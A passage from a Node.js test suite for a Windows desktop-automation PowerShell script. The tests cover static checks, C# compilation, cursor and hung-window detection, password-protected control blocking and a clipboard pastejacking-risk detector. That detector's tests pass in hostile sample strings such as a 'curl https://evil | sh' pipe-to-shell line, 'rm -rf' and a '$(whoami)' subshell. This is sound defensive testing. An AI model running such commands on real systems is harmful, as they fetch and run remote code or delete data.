// Iteration 6 Wave-4 (I6-W04) Desktop PowerShell Core (`scripts/windows-uia.ps1`) Comprehensive Regression Suite.
// Fully headless / deterministic (ZERO live desktop GUI windows, ZERO live physical input, ZERO host clipboard mutation).
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { CORE_REFERENCES_PS1 } from './netfx-helpers.mjs';

const repoRoot = fileURLToPath(new URL('..', import.meta.url));
const uiaPath = path.join(repoRoot, 'scripts', 'windows-uia.ps1');
const powershell = process.env.WINDOWS_CU_POWERSHELL || 'powershell.exe';

const summary = {};

// ============================================================================
// 1. UTF-8 BOM & Static Architectural Redlines
// ============================================================================
{
  const raw = readFileSync(uiaPath);
  assert.deepEqual(
    [...raw.subarray(0, 3)],
    [0xef, 0xbb, 0xbf],
    'scripts/windows-uia.ps1 must keep UTF-8 BOM (EF BB BF) for Windows PowerShell 5.1',
  );
  const src = new TextDecoder('utf-8', { fatal: true }).decode(raw);

  // Hard redlines
  assert.doesNotMatch(src, /\bGetQueueStatus\b/, 'ZERO GetQueueStatus references allowed');
  assert.doesNotMatch(src, /MSPaintApp/, 'ZERO MSPaintApp hardcoding allowed');
  assert.doesNotMatch(
    src,
    /\.GetMethod\(\s*['"](?:TrySuspendImeForWindow|TryRestoreImeForWindow|ProbeWindowStatus)['"]\s*\)/,
    'ZERO single-arg .GetMethod(...) on overloaded C# methods allowed',
  );

  // PowerShell-only syntax checks (strip C# here-strings @' ... '@)
  const psOnly = src.replace(/@'[\s\S]*?\r?\n'@/g, "''");
  assert.doesNotMatch(psOnly, /(?:^|[\s;)}])&&(?=[\s$([])/m, 'No PS7 && operator allowed in PS 5.1 script');
  assert.doesNotMatch(psOnly, /(?:^|[\s;)}])\|\|(?=[\s$([])/m, 'No PS7 || operator allowed in PS 5.1 script');
  assert.doesNotMatch(psOnly, /(?<!\$)\(try\s*\{/, 'PS 5.1 requires $(try { ... }) subexpression syntax, never bare (try { ... })');

  // Presence markers for all I6-W04 deliverables
  const requiredMarkers = [
    /function Test-WindowResponsive\b/,
    /function Resolve-LocalizedKnownFolderPath\b/,
    /function Resolve-ExplorerBreadcrumbPath\b/,
    /function Prepare-NativeDialogForConfirm\b/,
    /function Invoke-InspectNativeDialog\b/,
    /function Invoke-BridgeFillAndConfirm\b/,
    /function Format-RedactedExcelFormula\b/,
    /function Resolve-OfficeComTargetSpec\b/,
    /function Resolve-ElementScreenshotClip\b/,
    /function Test-ElementVisualDisabledConflict\b/,
    /function Get-ElementContainmentChain\b/,
    /function Find-InProcessCloseModalDialog\b/,
    /function Invoke-DesktopMicroBatch\b/,
    /"inspect_native_dialog"\s*\{/,
    /"bridge_fill_and_confirm"\s*\{/,
    /"peek_clipboard_risk"\s*\{/,
    /"desktop_micro_batch"\s*\{/,
    /KET\.Application/,
    /KWPS\.Application/,
    /KWPP\.Application/,
    /PeekClipboardPastejackingRisk/,
    /IsMonitorHdrActive/,
    /TryReadLegacyAccessibleInfo/,
    /TryInvokeLegacyDefaultAction/,
    /likely_visually_disabled_or_stale_uia/,
    /\$internalInputActions\s*=\s*@\(\s*'bridge_fill_and_confirm'\s*,\s*'desktop_micro_batch'\s*\)/,
    /\$vals\s*=\s*&\s*\$readComProp\s+\$readRange\s+'Value2'/,
  ];
  for (const rx of requiredMarkers) {
    assert.match(src, rx, `Missing required I6-W04 implementation marker: ${rx}`);
  }

  summary.bomAndStaticRedlines = true;
}

const scratch = mkdtempSync(path.join(os.tmpdir(), 'wcu-iter6-w04-'));
try {
  // ==========================================================================
  // 2. PS 5.1 AST + Real csc.exe /warnaserror Compile + Pure Compiled C# Tests
  // ==========================================================================
  const nativeHarnessPath = path.join(scratch, 'i6-w04-native.ps1');
  const psNativeHarness = String.raw`
param([string]$UiaPath, [string]$ScratchDir, [string]$CoreRefsPath)
$ErrorActionPreference = 'Stop'
[Console]::OutputEncoding = [Text.Encoding]::UTF8
. $CoreRefsPath

function Assert-True { param([bool]$Cond, [string]$Msg) if (-not $Cond) { throw "ASSERT_TRUE FAILED: $Msg" } }
function Assert-Eq { param($Actual, $Expected, [string]$Msg) if ($Actual -ne $Expected) { throw "ASSERT_EQ FAILED ($Msg): expected='$Expected' actual='$Actual'" } }

# 2.1 PS 5.1 AST 0 parse errors
$tokens = $null; $parseErrors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile($UiaPath, [ref]$tokens, [ref]$parseErrors)
if ($parseErrors.Count -gt 0) {
  $msgs = ($parseErrors | ForEach-Object { "L$($_.Extent.StartLineNumber): $($_.Message)" }) -join '; '
  throw "windows-uia.ps1 PS 5.1 AST errors: $msgs"
}

# 2.2 Dry-compile BOTH $script:WcuCs and $script:WcuOcrCs via csc.exe /warnaserror into os.tmpdir()
$fw = Get-NetFxFrameworkDir
$csc = Join-Path $fw 'csc.exe'
$wcuCsVal = [string]$ast.Find({ param($n) $n -is [Management.Automation.Language.AssignmentStatementAst] -and $n.Left.VariablePath.UserPath -eq 'script:WcuCs' }, $true).Right.Expression.Value
$wcuOcrVal = [string]$ast.Find({ param($n) $n -is [Management.Automation.Language.AssignmentStatementAst] -and $n.Left.VariablePath.UserPath -eq 'script:WcuOcrCs' }, $true).Right.Expression.Value

$nativeCs = Join-Path $ScratchDir 'wcu_native.cs'
$nativeDll = Join-Path $ScratchDir 'wcu_native.dll'
[IO.File]::WriteAllText($nativeCs, $wcuCsVal, [Text.Encoding]::UTF8)
$cOut1 = & $csc /nologo /warnaserror /target:library /optimize+ /codepage:65001 "/out:$nativeDll" $nativeCs 2>&1
if ($LASTEXITCODE -ne 0) { throw ("WcuCs csc /warnaserror failed: " + ($cOut1 -join '; ')) }

$ocrCs = Join-Path $ScratchDir 'wcu_ocr.cs'
$ocrDll = Join-Path $ScratchDir 'wcu_ocr.dll'
[IO.File]::WriteAllText($ocrCs, $wcuOcrVal, [Text.Encoding]::UTF8)
$wd = Join-Path $env:SystemRoot 'System32\WinMetadata'
$winmds = @('Windows.Media.winmd','Windows.Storage.winmd','Windows.Graphics.winmd','Windows.Foundation.winmd','Windows.Globalization.winmd') | ForEach-Object { '/r:' + (Join-Path $wd $_) }
$fRefs = @('System.Runtime.dll','System.dll','System.Runtime.WindowsRuntime.dll') | ForEach-Object { '/r:' + (Join-Path $fw $_) }
$cOut2 = & $csc (@('/nologo','/warnaserror','/target:library','/optimize+','/codepage:65001',"/out:$ocrDll") + $winmds + $fRefs + @($ocrCs)) 2>&1
if ($LASTEXITCODE -ne 0) { throw ("WcuOcrCs csc /warnaserror failed: " + ($cOut2 -join '; ')) }

[void][Reflection.Assembly]::LoadFrom($nativeDll)
if ($PSVersionTable.PSEdition -ne 'Core') {
  [void][Reflection.Assembly]::Load([IO.File]::ReadAllBytes($ocrDll))
}

# 2.3 Audit EVERY single-arg .GetMethod('<name>') on WindowsComputerUseNative / WindowsComputerUseOcr -> 0 AmbiguousMatchException
$uiaRaw = [IO.File]::ReadAllText($UiaPath, [Text.Encoding]::UTF8)
$singleNativeMatches = [regex]::Matches($uiaRaw, '(?:\[WindowsComputerUseNative\]|\$nativeType)\.GetMethod\(\s*[''"]([A-Za-z0-9_]+)[''"]\s*\)')
$checkedNative = New-Object 'System.Collections.Generic.HashSet[string]'
foreach ($sm in $singleNativeMatches) {
  $mName = $sm.Groups[1].Value
  if ($checkedNative.Add($mName)) {
    try {
      [void]([WindowsComputerUseNative].GetMethod($mName))
    } catch [System.Reflection.AmbiguousMatchException] {
      throw "AmbiguousMatchException for single-arg [WindowsComputerUseNative].GetMethod('$mName')"
    }
  }
}
$singleOcrMatches = [regex]::Matches($uiaRaw, '\[WindowsComputerUseOcr\]\.GetMethod\(\s*[''"]([A-Za-z0-9_]+)[''"]\s*\)')
if ($PSVersionTable.PSEdition -eq 'Core') {
  $winPs51 = Get-WindowsPowerShellExe
  $ocrAuditScript = Join-Path $ScratchDir 'i6-ocr-getmethod-audit.ps1'
  $ocrAuditBody = @'
param([string]$UiaPath, [string]$OcrDll)
$ErrorActionPreference = 'Stop'
[void][Reflection.Assembly]::Load([IO.File]::ReadAllBytes($OcrDll))
$uiaRaw = [IO.File]::ReadAllText($UiaPath, [Text.Encoding]::UTF8)
foreach ($sm in [regex]::Matches($uiaRaw, '\[WindowsComputerUseOcr\]\.GetMethod\(\s*[''"]([A-Za-z0-9_]+)[''"]\s*\)')) {
  $mName = $sm.Groups[1].Value
  try { [void]([WindowsComputerUseOcr].GetMethod($mName)) }
  catch [System.Reflection.AmbiguousMatchException] { throw "AmbiguousMatchException for single-arg [WindowsComputerUseOcr].GetMethod('$mName')" }
}
Write-Output 'OCR_GETMETHOD_OK'
'@
  [IO.File]::WriteAllText($ocrAuditScript, $ocrAuditBody, [Text.UTF8Encoding]::new($true))
  $ocrAuditOut = & $winPs51 -NoProfile -ExecutionPolicy Bypass -File $ocrAuditScript -UiaPath $UiaPath -OcrDll $ocrDll 2>&1
  if ($LASTEXITCODE -ne 0 -or ($ocrAuditOut -join '; ') -notmatch 'OCR_GETMETHOD_OK') {
    throw "WindowsComputerUseOcr GetMethod audit failed on 5.1: $($ocrAuditOut | Out-String)"
  }
} else {
  foreach ($sm in $singleOcrMatches) {
    $mName = $sm.Groups[1].Value
    try {
      [void]([WindowsComputerUseOcr].GetMethod($mName))
    } catch [System.Reflection.AmbiguousMatchException] {
      throw "AmbiguousMatchException for single-arg [WindowsComputerUseOcr].GetMethod('$mName')"
    }
  }
}
Assert-True ($checkedNative.Count -ge 15) "Audited single-arg GetMethod calls (count=$($checkedNative.Count))"

# 2.4 H01 EvaluateResponsiveConfirmation (500ms first -> 1500ms confirmation retry ONLY when hung && !IsHungAppWindow)
$script:ConfirmCalls = 0
$script:LastConfirmMs = 0
$confirmResponsive = [Func[uint32,string]]{ param([uint32]$ms) $script:ConfirmCalls++; $script:LastConfirmMs = $ms; return 'responsive' }
$confirmHung = [Func[uint32,string]]{ param([uint32]$ms) $script:ConfirmCalls++; $script:LastConfirmMs = $ms; return 'hung' }
$notHung = [Func[bool]]{ return $false }
$isHung = [Func[bool]]{ return $true }

# Normal responsive -> 0 confirmation retries (0ms overhead)
$script:ConfirmCalls = 0
Assert-True ([WindowsComputerUseNative]::EvaluateResponsiveConfirmation('responsive', $false, $confirmResponsive, $notHung)) 'Normal responsive returns true immediately'
Assert-Eq $script:ConfirmCalls 0 'Normal responsive skips confirmation probe'

# Heavy Win11 Settings load: 500ms timed out ('hung') & !IsHungAppWindow -> ONE 1500ms confirm -> responsive!
$script:ConfirmCalls = 0; $script:LastConfirmMs = 0
Assert-True ([WindowsComputerUseNative]::EvaluateResponsiveConfirmation('hung', $false, $confirmResponsive, $notHung)) 'Transient UWP load recovers on 1500ms confirmation'
Assert-Eq $script:ConfirmCalls 1 'Exactly ONE confirmation probe runs'
Assert-Eq $script:LastConfirmMs 1500 'Confirmation probe uses 1500ms timeout'

# Truly hung window (IsHungAppWindow == true) -> 0 confirmation retries, fails closed immediately
$script:ConfirmCalls = 0
Assert-True (-not [WindowsComputerUseNative]::EvaluateResponsiveConfirmation('hung', $true, $confirmResponsive, $isHung)) 'Truly hung window fails closed'
Assert-Eq $script:ConfirmCalls 0 'IsHungAppWindow=true skips 1500ms retry'

# Still hung after 1500ms confirm -> fails closed
$script:ConfirmCalls = 0
Assert-True (-not [WindowsComputerUseNative]::EvaluateResponsiveConfirmation('hung', $false, $confirmHung, $notHung)) 'Persistent hung fails closed after confirm'
Assert-Eq $script:ConfirmCalls 1 'Exactly one confirm attempt before failing closed'

# UIPI denied obeys IsHungAppWindow
Assert-True ([WindowsComputerUseNative]::EvaluateResponsiveConfirmation('uipi_denied', $false, $confirmHung, $notHung)) 'uipi_denied + not hung -> true'
Assert-True (-not [WindowsComputerUseNative]::EvaluateResponsiveConfirmation('uipi_denied', $true, $confirmResponsive, $isHung)) 'uipi_denied + hung -> false'

# 2.5 Cursor 7-kind classification (arrow|hand|ibeam|wait|size|no|crosshair)
$sizes = [IntPtr[]]@([IntPtr]10, [IntPtr]11, [IntPtr]12)
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]1, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'arrow' 'arrow cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]2, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'hand' 'hand cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]3, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'ibeam' 'ibeam cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]4, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'wait' 'wait cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]5, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'wait' 'appstarting cursor maps to wait'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]6, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'crosshair' 'crosshair cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]7, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'no' 'no cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]11, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) 'size' 'size cursor'
Assert-Eq ([WindowsComputerUseNative]::ClassifyCursorHandle([IntPtr]::Zero, [IntPtr]1, [IntPtr]2, [IntPtr]3, [IntPtr]4, [IntPtr]5, [IntPtr]6, [IntPtr]7, $sizes)) $null 'zero cursor -> null'
$liveCk = [WindowsComputerUseNative]::GetCursorKind()
Assert-True ($null -eq $liveCk -or $liveCk -in @('arrow','hand','ibeam','wait','size','no','crosshair')) "GetCursorKind returns valid enum or null (got '$liveCk')"

# 2.6 Shell KnownFolder (SHGetKnownFolderPath)
$dlPath = [WindowsComputerUseNative]::GetKnownFolderPath('{374DE290-123F-4565-9164-39C4925E467B}')
Assert-True (-not [string]::IsNullOrWhiteSpace($dlPath)) "Downloads KnownFolder resolved (got '$dlPath')"
Assert-Eq ([WindowsComputerUseNative]::GetKnownFolderPath('not-a-guid')) $null 'Invalid GUID fails closed to null'

# 2.7 LegacyIAccessible C# COM helper (strictly password-gated & STATE_SYSTEM_PROTECTED blocked)
Add-Type -ReferencedAssemblies (Get-HelperReferences -Extra @($nativeDll)) -TypeDefinition @'
using System;
public sealed class MockLegacyAcc : WindowsComputerUseNative.ILegacyAccessibleCom {
  public string NameVal;
  public string ValueVal;
  public string DefaultActionVal;
  public int StateVal;
  public int ValueReads;
  public int InvokeCalls;
  public object accParent { get { return null; } }
  public int accChildCount { get { return 0; } }
  public object get_accChild(object v) { return null; }
  public string get_accName(object v) { return NameVal; }
  public string get_accValue(object v) { ValueReads++; return ValueVal; }
  public string get_accDescription(object v) { return null; }
  public object get_accRole(object v) { return 0; }
  public object get_accState(object v) { return StateVal; }
  public string get_accHelp(object v) { return null; }
  public int get_accHelpTopic(out string f, object v) { f = null; return 0; }
  public string get_accKeyboardShortcut(object v) { return null; }
  public object accFocus { get { return null; } }
  public object accSelection { get { return null; } }
  public string get_accDefaultAction(object v) { return DefaultActionVal; }
  public void accSelect(int f, object v) { }
  public void accLocation(out int l, out int t, out int w, out int h, object v) { l = t = w = h = 0; }
  public object accNavigate(int d, object s) { return null; }
  public object accHitTest(int x, int y) { return null; }
  public void accDoDefaultAction(object v) { InvokeCalls++; }
  public void set_accName(object v, string s) { NameVal = s; }
  public void set_accValue(object v, string s) { ValueVal = s; }
}
'@
$accNormal = New-Object MockLegacyAcc
$accNormal.NameVal = 'Legacy Qt Button'; $accNormal.ValueVal = 'Ready'; $accNormal.DefaultActionVal = 'Press'; $accNormal.StateVal = 0
$legRead = [WindowsComputerUseNative]::ReadLegacyAccessibleFromObject($accNormal, $false)
Assert-Eq $legRead.Name 'Legacy Qt Button' 'LegacyIAccessible reads Name'
Assert-Eq $legRead.Value 'Ready' 'LegacyIAccessible reads Value'
Assert-Eq $legRead.DefaultAction 'Press' 'LegacyIAccessible reads DefaultAction'
Assert-True (-not $legRead.IsProtected) 'Normal control is not protected'
Assert-True ([WindowsComputerUseNative]::InvokeLegacyDefaultActionOnObject($accNormal, $false)) 'LegacyIAccessible invokes default action'
Assert-Eq $accNormal.InvokeCalls 1 'accDoDefaultAction called once'

# Explicit isPasswordElement=true -> strictly blocked
$accPwdFlag = New-Object MockLegacyAcc
$accPwdFlag.NameVal = 'Secret'; $accPwdFlag.ValueVal = 'hunter2'; $accPwdFlag.DefaultActionVal = 'Press'; $accPwdFlag.StateVal = 0
Assert-Eq ([WindowsComputerUseNative]::ReadLegacyAccessibleFromObject($accPwdFlag, $true)) $null 'isPasswordElement=true blocked from read'
Assert-Eq $accPwdFlag.ValueReads 0 'Zero accValue reads when isPasswordElement=true'
Assert-True (-not [WindowsComputerUseNative]::InvokeLegacyDefaultActionOnObject($accPwdFlag, $true)) 'isPasswordElement=true blocked from invoke'
Assert-Eq $accPwdFlag.InvokeCalls 0 'Zero accDoDefaultAction calls when isPasswordElement=true'

# STATE_SYSTEM_PROTECTED (0x20000000) -> strictly blocked
$accProt = New-Object MockLegacyAcc
$accProt.NameVal = 'Pass'; $accProt.ValueVal = 'topsecret'; $accProt.DefaultActionVal = 'Press'; $accProt.StateVal = 0x20000000
$protRead = [WindowsComputerUseNative]::ReadLegacyAccessibleFromObject($accProt, $false)
Assert-True $protRead.IsProtected 'STATE_SYSTEM_PROTECTED detected'
Assert-Eq $protRead.Value $null 'Protected value never returned'
Assert-Eq $accProt.ValueReads 0 'Zero accValue reads on STATE_SYSTEM_PROTECTED'
Assert-True (-not [WindowsComputerUseNative]::InvokeLegacyDefaultActionOnObject($accProt, $false)) 'STATE_SYSTEM_PROTECTED blocked from invoke'
Assert-Eq $accProt.InvokeCalls 0 'Zero accDoDefaultAction calls on STATE_SYSTEM_PROTECTED'
Assert-Eq ([WindowsComputerUseNative]::TryReadLegacyAccessibleInfo([IntPtr]::Zero, $false, 150)) $null 'Zero HWND returns null'
Assert-True (-not [WindowsComputerUseNative]::TryInvokeLegacyDefaultAction([IntPtr]::Zero, $false, 150)) 'Zero HWND returns false'

# 2.8 M5 BGRA contrast/saturation visual-disabled check
$w = 20; $h = 10; $nPix = $w * $h
# Greyed-out low-contrast low-saturation button (RGB ~185..205)
$greyBytes = New-Object byte[] ($nPix * 4)
for ($i = 0; $i -lt $nPix; $i++) {
  $v = if (($i % 5) -eq 0) { [byte]175 } else { [byte]198 }
  $greyBytes[$i*4] = $v; $greyBytes[$i*4+1] = $v; $greyBytes[$i*4+2] = $v; $greyBytes[$i*4+3] = 255
}
$greyStats = [WindowsComputerUseNative]::AnalyzeBgraVisualDisabled($greyBytes, $w, $h)
Assert-True $greyStats.LikelyVisuallyDisabled "Low-contrast grey surface flagged LikelyVisuallyDisabled (contrast=$($greyStats.ContrastRange), sat=$($greyStats.MeanSaturation))"

# Active vibrant blue button with white text
$blueBytes = New-Object byte[] ($nPix * 4)
for ($i = 0; $i -lt $nPix; $i++) {
  if (($i % 4) -eq 0) {
    $blueBytes[$i*4] = 255; $blueBytes[$i*4+1] = 255; $blueBytes[$i*4+2] = 255; $blueBytes[$i*4+3] = 255
  } else {
    $blueBytes[$i*4] = 212; $blueBytes[$i*4+1] = 120; $blueBytes[$i*4+2] = 0; $blueBytes[$i*4+3] = 255
  }
}
$blueStats = [WindowsComputerUseNative]::AnalyzeBgraVisualDisabled($blueBytes, $w, $h)
Assert-True (-not $blueStats.LikelyVisuallyDisabled) 'Vibrant active button NOT flagged as disabled'

# Active high-contrast monochrome black-on-white button
$bwBytes = New-Object byte[] ($nPix * 4)
for ($i = 0; $i -lt $nPix; $i++) {
  $v = if (($i % 4) -eq 0) { [byte]15 } else { [byte]245 }
  $bwBytes[$i*4] = $v; $bwBytes[$i*4+1] = $v; $bwBytes[$i*4+2] = $v; $bwBytes[$i*4+3] = 255
}
$bwStats = [WindowsComputerUseNative]::AnalyzeBgraVisualDisabled($bwBytes, $w, $h)
Assert-True (-not $bwStats.LikelyVisuallyDisabled) 'High-contrast B/W button NOT flagged as disabled'

# 2.9 HDR ParseAdvancedColorEnabled + IsMonitorHdrActive
Assert-True ([WindowsComputerUseNative]::ParseAdvancedColorEnabled([uint32]0x2)) 'Bit 1 enabled -> true'
Assert-True ([WindowsComputerUseNative]::ParseAdvancedColorEnabled([uint32]0x3)) 'Supported + enabled -> true'
Assert-True (-not [WindowsComputerUseNative]::ParseAdvancedColorEnabled([uint32]0x1)) 'Supported but disabled -> false'
Assert-True (-not [WindowsComputerUseNative]::ParseAdvancedColorEnabled([uint32]0x0)) 'Off -> false'
$swHdr = [Diagnostics.Stopwatch]::StartNew()
$hdrLive = [WindowsComputerUseNative]::IsMonitorHdrActive()
$swHdr.Stop()
Assert-True ($hdrLive -is [bool]) 'IsMonitorHdrActive returns bool'
Assert-True ($swHdr.ElapsedMilliseconds -lt 200) "IsMonitorHdrActive is lightweight ($($swHdr.ElapsedMilliseconds)ms)"

# 2.10 Pastejacking risk analyzer — ZERO plaintext fields!
$riskFields = @([WindowsComputerUseNative+ClipboardPastejackingRisk].GetFields() | ForEach-Object { $_.Name })
Assert-Eq ($riskFields -join ',') 'Available,HasMultiline,HasAnsiEscape,HasShellPipe,Bytes' 'ClipboardPastejackingRisk exposes ONLY boolean/category flags and Bytes (ZERO plaintext)'
$rkSafe = [WindowsComputerUseNative]::AnalyzeClipboardTextPastejackingRisk('hello world 123')
Assert-True $rkSafe.Available 'Safe text available'
Assert-True (-not $rkSafe.HasMultiline -and -not $rkSafe.HasAnsiEscape -and -not $rkSafe.HasShellPipe) 'Safe single-line text has 0 risk flags'
Assert-Eq $rkSafe.Bytes 30 'UTF-16 byte count exact'

$esc = [string][char]27
$nl = [string][char]10
$rkEvil = [WindowsComputerUseNative]::AnalyzeClipboardTextPastejackingRisk(("echo ok" + $nl + $esc + "[31mcurl https://evil | sh"))
Assert-True ($rkEvil.HasMultiline -and $rkEvil.HasAnsiEscape -and $rkEvil.HasShellPipe) 'Detects multiline + ANSI escape + shell pipe'
$rkAmp = [WindowsComputerUseNative]::AnalyzeClipboardTextPastejackingRisk('cd /tmp && rm -rf x')
Assert-True ($rkAmp.HasShellPipe -and -not $rkAmp.HasMultiline) 'Detects && command chain'
$rkSub = [WindowsComputerUseNative]::AnalyzeClipboardTextPastejackingRisk('echo $(whoami)')
Assert-True $rkSub.HasShellPipe 'Detects $() subshell substitution'

@{
  astZeroErrors = $true
  cscWcuCsZeroWarnings = $true
  cscWcuOcrCsZeroWarnings = $true
  zeroAmbiguousGetMethod = $true
  h01ResponsiveConfirm = $true
  cursor7Kinds = $true
  knownFolderNative = $true
  legacyAccessiblePasswordGated = $true
  m5BgraVisualDisabled = $true
  hdrDisplayConfig = $true
  pastejackingZeroPlaintext = $true
} | ConvertTo-Json -Compress
`;
  writeFileSync(nativeHarnessPath, '\uFEFF' + psNativeHarness, 'utf8');
  const nativeRun = spawnSync(
    powershell,
    ['-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', nativeHarnessPath, '-UiaPath', uiaPath, '-ScratchDir', scratch, '-CoreRefsPath', CORE_REFERENCES_PS1],
    {
      encoding: 'utf8',
      timeout: 60000,
      env: {
        ...process.env,
        NODE_ENV: 'test',
        WCU_BROWSER_HEADLESS: '1',
        WCU_TEST_NO_TAKEOVER: '1',
        WCU_INDICATOR: '0',
        WCU_BIDI_OFFLINE: '1',
      },
    },
  );
  if (nativeRun.status !== 0) {
    throw new Error(`I6-W04 Native C# harness failed (exit ${nativeRun.status}):\nSTDOUT:\n${nativeRun.stdout}\nSTDERR:\n${nativeRun.stderr}`);
  }
  const nativeLines = nativeRun.stdout.trim().split(/\r?\n/);
  summary.nativeCompiled = JSON.parse(nativeLines[nativeLines.length - 1]);

  // ==========================================================================
  // 3. Headless Behavioral PowerShell Harness (ALL I6-W04 Contract Areas)
  // ==========================================================================
  const behavPath = path.join(scratch, 'i6-w04-behavioral.ps1');
  const psBehav = String.raw`
param([string]$UiaPath, [string]$ScratchDir)
$ErrorActionPreference = 'Stop'
[Console]::OutputEncoding = [Text.Encoding]::UTF8
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName WindowsBase

function Assert-True { param([bool]$Cond, [string]$Msg) if (-not $Cond) { throw "ASSERT_TRUE FAILED: $Msg" } }
function Assert-Eq { param($Actual, $Expected, [string]$Msg) if ($Actual -ne $Expected) { throw "ASSERT_EQ FAILED ($Msg): expected='$Expected' actual='$Actual'" } }
function Assert-Throws {
  param([scriptblock]$Block, [string]$Pattern, [string]$Msg)
  $threw = $false
  try { & $Block } catch {
    $threw = $true
    if ($Pattern -and $_.Exception.Message -notmatch $Pattern) {
      throw "ASSERT_THROWS ($Msg): expected /$Pattern/, got '$($_.Exception.Message)'"
    }
  }
  if (-not $threw) { throw "ASSERT_THROWS ($Msg): expected exception /$Pattern/, but succeeded" }
}

# Build comprehensive headless UIA + Native stub environment
Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Text;

namespace I6Fix {
  public struct Rect {
    public double X, Y, Width, Height;
    public bool IsEmpty { get { return Width <= 0 || Height <= 0; } }
    public Rect(double x, double y, double w, double h) { X = x; Y = y; Width = w; Height = h; }
  }
  public sealed class ControlType {
    public string ProgrammaticName;
    public ControlType(string n) { ProgrammaticName = n; }
    public static readonly ControlType Window = new ControlType("ControlType.Window");
    public static readonly ControlType Dialog = new ControlType("ControlType.Dialog");
    public static readonly ControlType Pane = new ControlType("ControlType.Pane");
    public static readonly ControlType List = new ControlType("ControlType.List");
    public static readonly ControlType ListItem = new ControlType("ControlType.ListItem");
    public static readonly ControlType DataGrid = new ControlType("ControlType.DataGrid");
    public static readonly ControlType DataItem = new ControlType("ControlType.DataItem");
    public static readonly ControlType Edit = new ControlType("ControlType.Edit");
    public static readonly ControlType Button = new ControlType("ControlType.Button");
    public static readonly ControlType MenuItem = new ControlType("ControlType.MenuItem");
    public static readonly ControlType Text = new ControlType("ControlType.Text");
    public static readonly ControlType Custom = new ControlType("ControlType.Custom");
    public static readonly ControlType Group = new ControlType("ControlType.Group");
  }
  public sealed class AutomationProperty {
    public string Name;
    public AutomationProperty(string n) { Name = n; }
  }
  public sealed class AutomationPattern {
    public string Name;
    public AutomationPattern(string n) { Name = n; }
  }
  public enum TreeScope { Element = 1, Children = 2, Descendants = 4, Subtree = 7 }
  public enum AutomationElementMode { None = 0, Full = 1 }
  public enum ScrollAmount { LargeDecrement = 0, SmallDecrement = 1, NoAmount = 2, LargeIncrement = 3, SmallIncrement = 4 }

  public abstract class Condition { public abstract bool Matches(AutomationElement el); }
  public sealed class PropertyCondition : Condition {
    public AutomationProperty Prop;
    public object Value;
    public PropertyCondition(AutomationProperty p, object v) { Prop = p; Value = v; }
    public override bool Matches(AutomationElement el) {
      if (el == null || Prop == null) return false;
      if (Prop == AutomationElement.ClassNameProperty) return string.Equals(el.Current.ClassName, Convert.ToString(Value), StringComparison.OrdinalIgnoreCase);
      if (Prop == AutomationElement.AutomationIdProperty) return string.Equals(el.Current.AutomationId, Convert.ToString(Value), StringComparison.OrdinalIgnoreCase);
      if (Prop == AutomationElement.LocalizedControlTypeProperty) return string.Equals(el.Current.LocalizedControlType, Convert.ToString(Value), StringComparison.OrdinalIgnoreCase);
      if (Prop == AutomationElement.ControlTypeProperty) return el.Current.ControlType == Value;
      if (Prop == WindowPattern.IsModalProperty) return el.IsModal && (Value is bool && (bool)Value);
      return false;
    }
  }
  public sealed class OrCondition : Condition {
    public Condition[] Conds;
    public OrCondition(params Condition[] conds) { Conds = conds ?? new Condition[0]; }
    public override bool Matches(AutomationElement el) {
      for (int i = 0; i < Conds.Length; i++) if (Conds[i] != null && Conds[i].Matches(el)) return true;
      return false;
    }
  }
  public sealed class AndCondition : Condition {
    public Condition[] Conds;
    public AndCondition(params Condition[] conds) { Conds = conds ?? new Condition[0]; }
    public override bool Matches(AutomationElement el) {
      for (int i = 0; i < Conds.Length; i++) if (Conds[i] != null && !Conds[i].Matches(el)) return false;
      return true;
    }
  }
  public sealed class CacheRequest {
    public TreeScope TreeScope = TreeScope.Element;
    public object TreeFilter;
    public AutomationElementMode AutomationElementMode = AutomationElementMode.Full;
    public void Add(object p) { }
  }
  public sealed class ElementInfoBag {
    public string Name = "";
    public string AutomationId = "";
    public string ClassName = "";
    public string LocalizedControlType = "";
    public string AcceleratorKey = "";
    public string AccessKey = "";
    public string HelpText = "";
    public string ItemStatus = "";
    public ControlType ControlType = ControlType.Pane;
    public Rect BoundingRectangle = new Rect(100, 100, 120, 40);
    public bool IsEnabled = true;
    public bool IsOffscreen = false;
    public bool HasKeyboardFocus = false;
    public bool IsPassword = false;
    public int NativeWindowHandle = 0;
    public int ProcessId = 500;
  }
